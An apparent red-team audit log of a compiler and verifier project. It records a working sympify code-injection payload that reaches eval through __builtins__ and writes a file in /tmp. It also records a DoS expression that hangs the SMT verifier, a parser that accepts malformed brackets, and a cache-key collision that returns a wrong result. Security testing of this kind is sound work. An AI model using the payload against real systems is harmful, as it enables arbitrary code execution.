---
title: transcript_session1_RT01_RT02_raw.log
tier: archive
lang: pt
source: docs/project/03_Prototipos_e_Benchmarks/AX-SEC-002A/transcript_session1_RT01_RT02_raw.log
html: documentacao/arquivo/03-prototipos-e-benchmarks-ax-sec-002a/transcript-session1-rt01-rt02-raw/index.html
---

# transcript_session1_RT01_RT02_raw.log

```
# Verbatim Captured Execution Transcript — Session 1 Sandbox Red-Team (RT-01, RT-02 & Front 1 Probes)
# Provenance Note: Captured directly from Linux sandbox execution prior to container reset.
# Re-executable verbatim against unpacked `AX-V2-001A_v2.0.0_AXIOM0_Monorepo.zip` (sha256: ca801c9ec8ebc530b8e8676dec3256ba3c8652ef373a359c3e90a045f5610648) via `python3 -B redteam_v2_deep_audit.py --repo <unpacked_dir>`.

=== [RT-01] sympy.sympify RCE & DoS (`axiomc/smt_verifier.py:_sym_parse`) ===
sympify in sp?: True __globals__ on sp.sympify?: True
__builtins__ type: <class 'dict'>
Does function have __builtins__ attribute directly in Python 3.10?! -> True
idx_eval=19, idx_bytes=57
Payload length: 348
SMT result: REJECTED !AXIOM-DELTA v0.1
STATUS:   REJECTED
TARGET:   @node #pwn_rce (#h_2cf1bfa8dae7)
STAGE:    SMT_UNKNOWN_FAIL_CLOSED (HiGHS-QF_LIA-Exact)
VIOLATED: Non-arithmetic expression '[*sympify.__builtins__.values()][19]([*sympify.__builtins__.values()][57]([111, 112, 101, 110, 40, 39, 47, 116, 109, 112, 47, 97, 120, 95, 115, 121, 109, 112, 105, 102, 121, 95, 114, 99, 101, 39, 44, 39, 119, 39, 41, 46, 119, 114, 105, 116, 101, 40, 39, 80, 87, 78, 69, 68, 95, 66, 89, 95, 83, 89, 77, 80, 73, 70, 89, 95, 82, 67, 69, 39, 41]))'
RCE FILE `/tmp/ax_sympify_rce` EXISTS?: True
RCE FILE CONTENT: 'PWNED_BY_SYMPIFY_RCE'
CONFIRMED DoS: `PRE: 9**9**7 >= 0` HUNG `verify_program_smt` > 1.5s!

=== [RT-02] Parser Accepting `%0 = ADD [n, 1` (Missing Closing `]`) ===
VULNERABLE: parse_l1, static_analyzer, smt_verifier, AND codegen_c ALL ACCEPTED `%0 = ADD [n, 1`!
Parsed Instruction: reg='%0', op='ADD', args='[n, 1' | SMT=PROVED

=== [Front 1.2] Merkle-DAG Cache Collision Swapping `#rate_a` and `#rate_b` ===
#caller Merkle hash 1 = #h_090634ae9df7 | #caller Merkle hash 2 = #h_090634ae9df7 (equal=True)
Program cache key 1   = ax_34c2eb2005d1fa5f | Program cache key 2 (reordered decls) = ax_34c2eb2005d1fa5f (COLLIDES WITH k1=True!)
Run 1 (#rate_a = x*2):  #caller(5) -> val=10 (expected 10, cache_hit=False)
Run 2 reordered (#rate_a = x*10): #caller(5) -> val=10 (EXPECTED 50, GOT 10, cache_hit=True)!
```
